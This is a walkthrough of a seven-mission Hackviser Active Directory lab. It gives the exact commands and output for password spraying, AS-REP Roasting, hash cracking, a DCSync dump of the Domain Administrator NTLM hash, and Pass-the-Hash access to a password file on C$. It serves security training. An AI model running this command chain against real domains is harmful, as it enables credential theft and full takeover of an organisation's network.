# Hackviser ZX305-SC0-004 — SMB & AD Analysis Lab

**Platform:** Hackviser  
**Type:** Analysis Lab (7 Missions)  
**Target:** Domain Controller clone at 54.78.151.69  
**Domain:** securityplus.local  
**OS:** Windows Server 2022 Build 20348  
**Hostname:** EC2AMAZ-NG953DK  

---

## Summary

A 7-mission lab focused on SMB and Active Directory enumeration and exploitation against a Windows Server 2022 Domain Controller. The missions progress from basic SMB reconnaissance through password spraying, AS-REP Roasting, DCSync attacks, and finally Pass-the-Hash to access sensitive files on the DC.

---

## Attack Chain

```
SMB Enumeration → Domain name + DC info
  → Password Spray → valid credentials (EvanO:123456)
    → LDAP Group Enumeration → group membership mapping
      → AS-REP Roasting → RubyL hash → cracked (Junior@last2)
        → adminCount check → RubyL is privileged
          → DCSync → Domain Administrator NTLM hash
            → Pass-the-Hash → SMB C$ share → passwords.txt
```

---

## Mission 1/7 — Domain Discovery

**Objective:** Find the domain name.

```bash
nxc smb 54.78.151.69
```

Output:
```
SMB  54.78.151.69  445  EC2AMAZ-NG953DK  [*] Windows Server 2022 Build 20348 x64
     (name:EC2AMAZ-NG953DK) (domain:securityplus.local) (signing:True) (SMBv1:None)
```

Key findings:
- **Domain:** securityplus.local
- **Hostname:** EC2AMAZ-NG953DK
- **SMB Signing:** True (relay attacks will not work)
- **Null Authentication:** True (anonymous enumeration possible)

**Answer:** `securityplus.local`

---

## Mission 2/7 — Server Time Discovery

**Objective:** Identify the TCP port that reveals the server time.

```bash
nmap -sC -sV -p 88 54.78.151.69
```

Output:
```
PORT   STATE SERVICE VERSION
88/tcp open  kerberos-sec  Microsoft Windows Kerberos
| krb5-enum-users:
|   Discovered Kerberos principals
|_    server time: 2026-12-30 15:38:44Z
```

**Important note:** Port 445 (SMB) also shows time via the `smb2-time` NSE script, but the expected answer is port 88 (Kerberos), which explicitly outputs `server time:` in the nmap default scripts (`-sC`).

**Answer:** `88`

---

## Mission 3/7 — Weak Password Audit

**Objective:** Find a user with a weak password using the provided user and password lists.

### Password Spraying

```bash
nxc smb 54.78.151.69 -u user.lst -p pass.lst -d securityplus.local --continue-on-success
```

The `--continue-on-success` flag is critical — without it, nxc stops after the first valid credential pair, potentially missing other weak accounts.

Output (relevant line):
```
SMB  54.78.151.69  445  EC2AMAZ-NG953DK  [+] securityplus.local\EvanO:123456
```

**Answer:** `EvanO` (password: `123456`)

---

## Mission 4/7 — Group Membership Count

**Objective:** Count the members of the Marketing group.

### LDAP Group Enumeration

```bash
nxc ldap 54.78.151.69 -u EvanO -p 123456 -d securityplus.local --groups
```

**Important:** The `--groups` flag only works with `nxc ldap`, not `nxc smb`. In newer versions of NetExec, this argument was moved to the LDAP protocol module.

Results:

| Group | Members |
|-------|---------|
| Domain Admins | 2 |
| helpdesk | 8 |
| security | 7 |
| **marketing** | **15** |

Verification with rpcclient:

```bash
rpcclient -U 'securityplus.local/EvanO%123456' 54.78.151.69 -c "enumdomgroups"
```

**Answer:** `15`

---

## Mission 5/7 — Kerberos Pre-Authentication Vulnerability

**Objective:** Find a user vulnerable to AS-REP Roasting.

### AS-REP Roasting

AS-REP Roasting targets accounts with the `DONT_REQUIRE_PREAUTH` flag set. These accounts respond to authentication requests without verifying the requester's identity, allowing offline cracking of their password hash.

```bash
impacket-GetNPUsers securityplus.local/EvanO:123456 -dc-ip 54.78.151.69 -request
```

Output:
```
Name   MemberOf                                        PasswordLastSet             UAC
-----  ----------------------------------------------  --------------------------  --------
RubyL  CN=marketing,CN=Users,DC=securityplus,DC=local  2026-12-30 10:38:44.221868  0x410200

$krb5asrep$23$RubyL@SECURITYPLUS.LOCAL:13b10288c2e59ef2...
```

Key observations:
- Using authenticated mode (`EvanO:123456`) finds users not in the original user list
- Unauthenticated mode only checks users you supply; authenticated mode queries the entire domain
- RubyL is a member of the Marketing group

**Answer:** `RubyL`

---

## Mission 6/7 — Domain Administrator Hash Extraction

**Objective:** Identify the high-privilege account and extract the Administrator hash.

### Step 1 — Crack the AS-REP Hash

```bash
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```

Result: `RubyL:Junior@last2` (cracked in under 1 second)

### Step 2 — Identify Privileged Accounts

```bash
nxc ldap 54.78.151.69 -u EvanO -p 123456 -d securityplus.local --admin-count
```

Output:
```
Administrator
krbtgt
RubyL          ← adminCount=1, privileged account!
```

The `adminCount=1` attribute indicates an account that is (or was) a member of a privileged group. RubyL has this flag, meaning they have elevated domain permissions.

### Step 3 — DCSync Attack

DCSync abuses Active Directory replication rights to request password hashes from the Domain Controller, as if the attacker were another DC in the domain.

```bash
impacket-secretsdump securityplus.local/RubyL:'Junior@last2'@54.78.151.69 -just-dc-user Administrator
```

Output:
```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:05ea25098d1b3bf62d7b321d03235a52:::
```

### Critical Distinction: Local SAM vs Domain Hash

Running `secretsdump` without `-just-dc-user` first dumps the **local SAM hashes**:
- Local SAM Administrator hash: `9082b9fc61a3a3df41627a59561e6e56`
- **Domain Administrator hash: `05ea25098d1b3bf62d7b321d03235a52`**

These are different! The local SAM hash is the machine's local Administrator account. The domain hash (obtained via DCSync/DRSUAPI) is the Domain Administrator account. Always use `-just-dc-user` or `-just-dc` to get domain credentials.

**Answer:** `05ea25098d1b3bf62d7b321d03235a52`

---

## Mission 7/7 — Accessing the Domain Controller

**Objective:** Use the Administrator hash to access the DC and find a password file on C:\.

### Pass-the-Hash via SMB

```bash
impacket-smbclient securityplus.local/Administrator@54.78.151.69 \
  -hashes aad3b435b51404eeaad3b435b51404ee:05ea25098d1b3bf62d7b321d03235a52
```

### Navigating the File System

```
# shares
# use C$
# ls
```

Found `passwords.txt` (484 bytes) in the root of C:\.

```
# cat passwords.txt
```

Contents:
```
SecurityPlus Service Credentials

1. Service Name: SecureVault
   Username: vaultUser01
   Password: Vp@ssw0rd2024!

2. Service Name: SafeNetScan
   Username: scanAgent47
   Password: SnScan$2024#Agent

3. Service Name: DataGuardian
   Username: guardData03
   Password: Dg#2024Secure!

4. Service Name: EncryptorElite
   Username: eliteUser04
   Password: EeEncrypt!2024

5. Service Name: PrivacyProtector
   Username: privacyUser05
   Password: Pp#2024Protect!
```

**Answer:** Contents of passwords.txt

---

## Tools Used

| Tool | Purpose |
|------|---------|
| nxc (NetExec) | SMB/LDAP enumeration, password spraying |
| nmap | Port scanning, service detection, NSE scripts |
| rpcclient | RPC-based domain group enumeration |
| impacket-GetNPUsers | AS-REP Roasting |
| hashcat | Hash cracking (mode 18200 for Kerberos AS-REP) |
| impacket-secretsdump | DCSync / credential dumping |
| impacket-smbclient | SMB file access with Pass-the-Hash |

---

## Key Takeaways

- **nxc smb vs ldap** — Flags like `--groups` have been moved to the LDAP protocol module in newer NetExec versions. If a flag does not work on SMB, try it on LDAP
- **Kerberos port 88** — Displays `server time:` in nmap default scripts (`-sC`), distinct from SMB's `smb2-time`
- **Password Spraying** — Always use `--continue-on-success` to find all valid credentials, not just the first match
- **Authenticated AS-REP Roasting** — With valid credentials, `GetNPUsers` queries the entire domain for vulnerable accounts, finding users not in the original wordlist
- **adminCount=1** — Indicates a privileged account, even if the user is not currently in Domain Admins. This attribute is set by the SDProp process and not always cleaned up after removal from privileged groups
- **Local SAM vs Domain Hash** — The Administrator hash in the local SAM database differs from the Domain Administrator hash. Use `-just-dc-user` for domain credentials via DCSync (DRSUAPI)
- **Pass-the-Hash** — Works even when SMB Signing is enabled. PtH authenticates directly with the NTLM hash; SMB Signing prevents relay attacks, not PtH
- **Defense Perspective** — This lab demonstrates why password policies matter (123456), why pre-authentication should never be disabled (AS-REP), and why privileged accounts need tight monitoring (DCSync detection)
